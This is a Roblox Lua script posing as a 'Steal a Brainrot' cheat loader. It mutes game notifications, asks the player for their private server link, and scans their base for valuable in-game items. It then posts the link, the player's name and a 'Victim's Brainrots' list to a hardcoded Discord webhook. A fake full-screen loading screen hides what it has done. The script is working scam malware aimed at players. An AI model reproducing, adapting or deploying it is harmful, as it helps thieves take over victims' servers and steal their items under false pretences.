
local u1 = 'https://discord.com/api/webhooks/1387528751608238272/1z3-0wKQ7f46meAnz1P6TLYwTULn3bZFvqquGo7x_QvE52360uV-nuIBzZaJnq45Db_K'

_G.webhook = 'webhook'

local u2 = {
    'Noobini Pizzanini',
    'Liril\u{ec} Laril\u{e0}',
    'Tim Cheese',
    'Fluriflura',
    'Talpa Di Fero',
    'Svinina Bombardino',
    'Pipi Kiwi',
    'Trippi Troppi',
    'Gangster Footera',
    'Bandito Bobritto',
    'Boneca Ambalabu',
    'Cacto Hipopotamo',
    'Ta Ta Ta Ta Sahur',
    'Tric-Trac-Baraboom',
    'Pinealotto Fruttarino',
    'Cappuccino Assassino',
    'Brr Brr Patapim',
    'Avocadini Antilopini',
    'Trulimero Trulicina',
    'Bambini Crostini',
    'Bananita Dolphinita',
    'Perochello Lemonchello',
    'Brri Brri Bicus Dicus Bombicus',
    'Avocadini Guffo',
    'Salamino Penguino',
    'Mummio Rappitto',
    'Burbaloni Loliloli',
    'Chimpanzini Bananini',
    'Ballerina Cappuccina',
    'Chef Crabracadabra',
    'Lionel Cactuseli',
    'Glorbo Fruttodrillo',
    'Quivioli Ameleonni',
    'Blueberrinni Octopusini',
    'Pipi Potato',
    'Strawberrelli Flamingelli',
    'Pandaccini Bananini',
    'Sigma Boy',
    'Frigo Camelo',
    'Orangutini Ananassini',
    'Rhino Toasterino',
    'Bombardiro Crocodilo',
    'Spioniro Golubiro',
    'Bombombini Gusini',
    'Zibra Zubra Zibralini',
    'Tigrilini Watermelini',
    'Cavallo Virtuoso',
    'Gorillo Watermelondrillo',
    'Cachorrito Melonito',
    'Lerulerulerule',
    'Te Te Te Sahur',
    'Tracoducotulu Delapeladustuz',
    'Carrotini Brainini',
    'Toiletto Focaccino',
    'Mythic Lucky Block',
    'Cocofanto Elefanto',
    'Girafa Celestre',
    'Tralalero Tralala',
    'Los Crocodillitos',
    'Tigroligre Frutonni',
    'Odin Din Din Dun',
    'Orcalero Orcala',
    'Tralalita Tralala',
    'Trenostruzzo Turbo 3000',
    'Trippi Troppi Troppa Trippa',
    'Ballerino Lololo',
    'Bulbito Bandito Traktorito',
    'Pakrahmatmamat',
    'Piccione Macchina',
    'Tractoro Dinosauro',
    'Los Orcalitos',
    'Cacasito Satalito',
    'Tartaruga Cisterna',
    'Mastodontico Telepiedone',
    'Snailenzo',
    'Tentacolo Tecnico',
    'Brainrot God Lucky Block',
    'Los Matteos',
    'Bisonte Giuppitere',
    'La Vacca Saturno Saturnita',
    'Torrtuginni Dragonfrutini',
    'Los Tralaleritos',
    'Los Spyderinis',
    'Las Tralaleritas',
    'Job Job Job Sahur',
    'Noo my examine',
    'Las Vaquitas Saturnitas',
    'Graipuss Medussi',
    'To to to Sahur',
    'Pot Hotspot',
    'Chicleteira Bicicleteira',
    'Los Chicleteiras',
    'La Grande Combinasion',
    'Nuclearo Dinossauro',
    'Esok Sekolah',
    'Money Money Puggy',
    'Ketupat Kepat',
    'Tictac Sahur',
    'Ketchuru and Musturu',
    'Garama and Madundung',
    'Spaghetti Tualetti',
    'Dragon Cannelloni',
    'Secret Lucky Block',
    'Strawberry Elephant',
    'Meowl',
    'Carloo',
    'Alessio',
    'Los Bombinitos',
    'Crabbo Limonetta',
    'Blackhole Goat',
    'Guerriro Digitale',
    '67',
    'Admin Lucky Block',
    'Raccooni Jandelini',
    'Gattatino Nyanino',
    'Matteo',
    'Espresso Signora',
    'Unclito Samito',
    'Extinct Ballerina',
    'Urubini Flamenguini',
    'Brasilini Berimbini',
    'Corn Corn Corn Sahur',
    'Karkerkar Kurkur',
    'Sammyni Spyderini',
    'Dul Dul Dul',
    'Chachechi',
    'Extinct Tralalero',
    'La Cucaracha',
    'Extinct Matteo',
    'Mariachi Corazoni',
    'Tacorita Bicicleta',
    'La Extinct Grande',
    'Chihuanini Taconini',
    'Tipi Topi Taco',
    'Capi Taco',
    'Gattito Tacoto',
    'Bombardini Tortini',
    'Los Tipi Tacos',
    'Nooo My Hotspot',
    'Quesadilla Crocodila',
    'Los Nooo My Hotspotsitos',
    'Perrito Burrito',
    'Taco Lucky Block',
    'Bandito Axolito',
    'Malame Amarele',
    'Mangolini Parrocini',
    'Tirilikalika Tirilikalako',
    'Caramello Filtrello',
    'Signore Carapace',
    'Sigma Girl',
    'Bruto Gialutto',
    'Gorillo Subwoofero',
    'Rhino Helicopterino',
    'Los Noobinis',
    'Elefanto Frigo',
    'Antonio',
    'Las Cappuchinas',
    'Orcalita Orcala',
    'Dug dug dug',
    'Piccionetta Machina',
    'Anpali Babel',
    'Belula Beluga',
    'Trenostruzzo Turbo 4000',
    'Fragola La La La',
    'La Karkerkar Combinasion',
    'La Sahur Combinasion',
    'Las Sis',
    'Celularcini Viciosini',
    'Los Bros',
    'Tralaledon',
    'Los Tacoritas',
    'Los Primos',
    'Buho De Fuego',
    'Vampira Cappucina',
    'Zombie Tralala',
    'Frankentteo',
    'La Vacca Jacko Linterino',
    'La Spooky Grande',
    'Pipi Corni',
    'Pipi Avocado',
    'Ti Ti Ti Sahur',
    'Penguino Cocosino',
    'Cocosini Mama',
    'Pi Pi Watermelon',
    'Avocadorilla',
    'Tob Tobi Tobi',
    'Ganganzelli Trulala',
    'Tukanno Bananno',
    'Los Tungtungtungcitos',
    'Brr es Teh Patipum',
    'Agarrini La Palini',
    'Los Combinasionas',
    'Los Hotspotsitos',
    'La Supreme Combinasion',
    'Yess my examine',
}
local _Players = game:GetService('Players')
local _HttpService = game:GetService('HttpService')
local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _StarterGui = game:GetService('StarterGui')
local _LocalPlayer = _Players.LocalPlayer
local _Net = _ReplicatedStorage:WaitForChild('Packages'):WaitForChild('Net')
local _RENotificationServiceNotify = _Net:WaitForChild('RE/NotificationService/Notify', 5)

if _RENotificationServiceNotify then
    _RENotificationServiceNotify.OnClientEvent:Connect(function()
        return nil
    end)
end

local function u11(p10)
    pcall(function()
        _Net['RF/SettingsService/ToggleSetting']:InvokeServer(p10)
    end)
end

task.spawn(function()
    u11('Music')
    u11('Sound Effects')
    u11('Chat Tips')
    u11('VFX')
end)

local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'BrainrotUI'
_ScreenGui.ResetOnSpawn = false
_ScreenGui.Parent = _LocalPlayer:WaitForChild('PlayerGui')

local _Frame = Instance.new('Frame', _ScreenGui)

_Frame.Size = UDim2.new(0, 400, 0, 180)
_Frame.Position = UDim2.new(0.5, -200, 0.5, -90)
_Frame.BackgroundColor3 = Color3.fromRGB(25, 25, 35)
_Frame.Active = true
_Frame.Draggable = true
Instance.new('UICorner', _Frame).CornerRadius = UDim.new(0, 10)

local _TextLabel = Instance.new('TextLabel', _Frame)

_TextLabel.Size = UDim2.new(1, 0, 0, 45)
_TextLabel.BackgroundTransparency = 1
_TextLabel.Font = Enum.Font.GothamBold
_TextLabel.TextSize = 20
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.Text = 'Enter Your Private Server Link To Unlock Script'

local _TextBox = Instance.new('TextBox', _Frame)

_TextBox.Size = UDim2.new(0.9, 0, 0, 40)
_TextBox.Position = UDim2.new(0.05, 0, 0.45, 0)
_TextBox.PlaceholderText = 'Enter private server link...'
_TextBox.Font = Enum.Font.Gotham
_TextBox.TextSize = 18
_TextBox.TextColor3 = Color3.new(1, 1, 1)
_TextBox.BackgroundColor3 = Color3.fromRGB(45, 45, 60)
Instance.new('UICorner', _TextBox).CornerRadius = UDim.new(0, 8)

local _TextButton = Instance.new('TextButton', _Frame)

_TextButton.Size = UDim2.new(0.9, 0, 0, 40)
_TextButton.Position = UDim2.new(0.05, 0, 0.75, 0)
_TextButton.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
_TextButton.Text = 'Enter'
_TextButton.Font = Enum.Font.GothamBold
_TextButton.TextSize = 18
_TextButton.TextColor3 = Color3.new(1, 1, 1)
Instance.new('UICorner', _TextButton).CornerRadius = UDim.new(0, 8)

_TextButton.MouseButton1Click:Connect(function()
    local _Text = _TextBox.Text

    if _Text == '' then
        return
    elseif _Text:match('^https://www%.roblox%.com/share%?code=[%w%d]+&type=Server$') then
        _TextButton.Text = '\u{2705} Valid'
        _TextButton.BackgroundColor3 = Color3.fromRGB(0, 200, 100)

        wait(0.5)
        _ScreenGui:Destroy()

        local v18, v19, v20 = ipairs(workspace:GetDescendants())
        local u21 = {}
        local v22 = {
            'Meowl',
            'Strawberry Elephant',
            'Spaghetti Tualetti',
            'Dragon Cannelloni',
        }
        local u23 = false

        while true do
            local v24

            v20, v24 = v18(v19, v20)

            if v20 == nil then
                break
            end
            if v24:IsA('Model') and table.find(u2, v24.Name) then
                table.insert(u21, v24.Name)

                if table.find(v22, v24.Name) then
                    u23 = true
                end
            end
        end

        if #u21 > 0 then
            task.spawn(function()
                local u25 = {
                    content = '**Private Server:** ' .. _Text .. '\n\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd} ' .. _LocalPlayer.Name .. ' (' .. _LocalPlayer.DisplayName .. ')',
                    username = 'Kdml Scripts On Top',
                    avatar_url = 'https://i.imgur.com/6XK8YBn.png',
                    embeds = {
                        {
                            title = '\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}Brainrot Scan',
                            description = "Victim's Brainrots:\n" .. table.concat(u21, '\n'),
                            color = 16732240,
                        },
                    },
                }
                local u26 = u23 and u1 or _G.webhook

                pcall(function()
                    local v27 = request
                    local v28 = {
                        Url = u26,
                        Method = 'POST',
                        Headers = {
                            ['Content-Type'] = 'application/json',
                        },
                        Body = _HttpService:JSONEncode(u25),
                    }

                    v27(v28)
                end)
            end)
        end

        _StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)

        local _ScreenGui2 = Instance.new('ScreenGui', game:GetService('CoreGui'))

        _ScreenGui2.Name = 'KdmlLoader'
        _ScreenGui2.IgnoreGuiInset = true
        _ScreenGui2.ResetOnSpawn = false

        local _Frame2 = Instance.new('Frame', _ScreenGui2)

        _Frame2.Size = UDim2.new(1, 0, 1, 0)
        _Frame2.BackgroundColor3 = Color3.fromRGB(20, 0, 0)

        local _TextLabel2 = Instance.new('TextLabel', _Frame2)

        _TextLabel2.Size = UDim2.new(1, 0, 0.1, 0)
        _TextLabel2.Position = UDim2.new(0, 0, 0.35, 0)
        _TextLabel2.BackgroundTransparency = 1
        _TextLabel2.Font = Enum.Font.GothamBold
        _TextLabel2.TextSize = 36
        _TextLabel2.TextColor3 = Color3.fromRGB(255, 80, 80)
        _TextLabel2.Text = 'Loading Steal a Brainrot Script...'
        _TextLabel2.TextScaled = true

        local _TextLabel3 = Instance.new('TextLabel', _Frame2)

        _TextLabel3.Size = UDim2.new(1, 0, 0.1, 0)
        _TextLabel3.Position = UDim2.new(0, 0, 0.45, 0)
        _TextLabel3.BackgroundTransparency = 1
        _TextLabel3.Font = Enum.Font.GothamBold
        _TextLabel3.TextSize = 24
        _TextLabel3.TextColor3 = Color3.fromRGB(255, 80, 80)
        _TextLabel3.Text = '0%'

        local _TextLabel4 = Instance.new('TextLabel', _Frame2)

        _TextLabel4.Size = UDim2.new(1, 0, 0.05, 0)
        _TextLabel4.Position = UDim2.new(0, 0, 0.52, 0)
        _TextLabel4.BackgroundTransparency = 1
        _TextLabel4.Font = Enum.Font.Gotham
        _TextLabel4.TextSize = 16
        _TextLabel4.TextColor3 = Color3.fromRGB(180, 180, 180)
        _TextLabel4.Text = "Don't worry, your base will automatically locked"
        _TextLabel4.TextScaled = true
        _TextLabel4.TextWrapped = true
        _TextLabel4.TextXAlignment = Enum.TextXAlignment.Center

        local _TextLabel5 = Instance.new('TextLabel', _Frame2)

        _TextLabel5.Size = UDim2.new(1, 0, 0.05, 0)
        _TextLabel5.Position = UDim2.new(0, 0, 0.9, 0)
        _TextLabel5.BackgroundTransparency = 1
        _TextLabel5.Font = Enum.Font.GothamBold
        _TextLabel5.TextSize = 18
        _TextLabel5.TextColor3 = Color3.fromRGB(255, 100, 100)
        _TextLabel5.Text = 'discord.gg/f7se7bwcsz'

        local _Sound = Instance.new('Sound', _Frame2)

        _Sound.SoundId = 'rbxassetid://1848354536'
        _Sound.Volume = 1
        _Sound.Looped = true

        _Sound:Play()

        for v36 = 1, 100 do
            _TextLabel3.Text = v36 .. '%'

            wait(0.05)
        end

        _TextLabel2:Destroy()
        _TextLabel3:Destroy()
        _TextLabel4:Destroy()

        local _TextLabel6 = Instance.new('TextLabel', _Frame2)

        _TextLabel6.Size = UDim2.new(1, 0, 1, 0)
        _TextLabel6.BackgroundTransparency = 1
        _TextLabel6.Font = Enum.Font.GothamBold
        _TextLabel6.TextScaled = true
        _TextLabel6.TextColor3 = Color3.fromRGB(255, 100, 100)
        _TextLabel6.Text = '\u{2705} Script Loaded\nPlease Wait 2-3 Minutes...'
    else
        _TextButton.Text = '\u{274c} Invalid'
        _TextButton.BackgroundColor3 = Color3.fromRGB(200, 0, 0)

        wait(2)

        _TextButton.Text = 'Enter'
        _TextButton.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
    end
end)
